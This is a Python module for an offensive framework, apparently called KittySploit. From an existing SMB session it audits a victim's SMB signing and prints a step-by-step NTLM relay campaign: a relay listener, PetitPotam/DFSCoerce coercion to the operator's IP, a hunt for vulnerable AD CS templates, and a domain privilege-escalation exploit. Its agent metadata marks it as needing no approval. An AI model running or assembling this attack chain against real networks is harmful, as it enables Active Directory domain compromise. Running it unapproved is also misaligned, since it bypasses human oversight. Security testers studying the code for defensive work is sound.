#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Operator playbook: NTLM relay + coercion from an SMB session."""

from kittysploit import *
from lib.protocols.smb.relay_audit import audit_smb_relay_surface
from lib.protocols.smb.smb_session_mixin import SMBSessionMixin


STEPS = [
    ("1", "post/smb/gather/relay_surface_audit", "Score signing/null/SMBv1 on victim"),
    ("2", "post/smb/gather/signing_matrix", "Compare DC/CA/file-server signing (extra_hosts)"),
    ("3", "listeners/... (ntlmrelay / http)", "Start relay listener on operator IP"),
    ("4", "post/smb/manage/ntlm_coerce", "PetitPotam/DFSCoerce → listener_ip"),
    ("5", "post/smb/manage/relay_coercion_router", "Merge LDAP AD CS hints + relay URLs"),
    ("6", "post/ldap/gather/adcs_templates", "If AD CS — find vulnerable templates"),
    ("7", "post/shell/windows/exploits/cve_2026_26128_smb_relay_privesc", "Domain privesc after relay"),
]


class Module(Post, SMBSessionMixin):
    __info__ = {
        "name": "SMB Relay Campaign Plan",
        "description": (
            "Prints a step-by-step module chain for NTLM relay/coercion from "
            "the current SMB foothold and audits the primary target."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.SMB,
        "tags": ["smb", "relay", "ad", "manage", "post"],
        "agent": {"risk": "passive", "approval_required": False, "produces": ["risk_signals"]},
    }

    listener_ip = OptString("", "Your relay/coercion callback IP (for step 4)", False)
    relay_victim = OptString("", "Host to relay to (default: session host)", False)

    def run(self):
        info = self.get_smb_connection_info()
        victim = str(self.relay_victim or info.get("host") or "").strip()
        port = int(info.get("port") or 445)
        listener = str(self.listener_ip or "").strip()

        if victim:
            report = audit_smb_relay_surface(victim, port=port, timeout=3.0)
            print_info("=" * 80)
            print_status(f"Relay victim audit: {victim}")
            print_info(f"  signing: {report.get('signing_status')}")
            print_info(f"  risk: {report.get('risk_level')} ({report.get('risk_score')})")
            if report.get("signing_status") == "required":
                print_warning("SMB signing required — classic cross-relay may fail")

        print_info("-" * 80)
        print_status("Suggested module chain")
        for num, mod, desc in STEPS:
            print_info(f"  [{num}] {mod}")
            print_info(f"       {desc}")

        if listener:
            print_info("-" * 80)
            print_status("Quick coerce command shape")
            print_info("  use post/smb/manage/ntlm_coerce")
            print_info(f"  set listener_ip {listener}")
            if victim:
                print_info(f"  set coerce_target {victim}")
            print_info("  run")

        print_success("Relay campaign plan ready — run steps in order in authorized lab")
        return True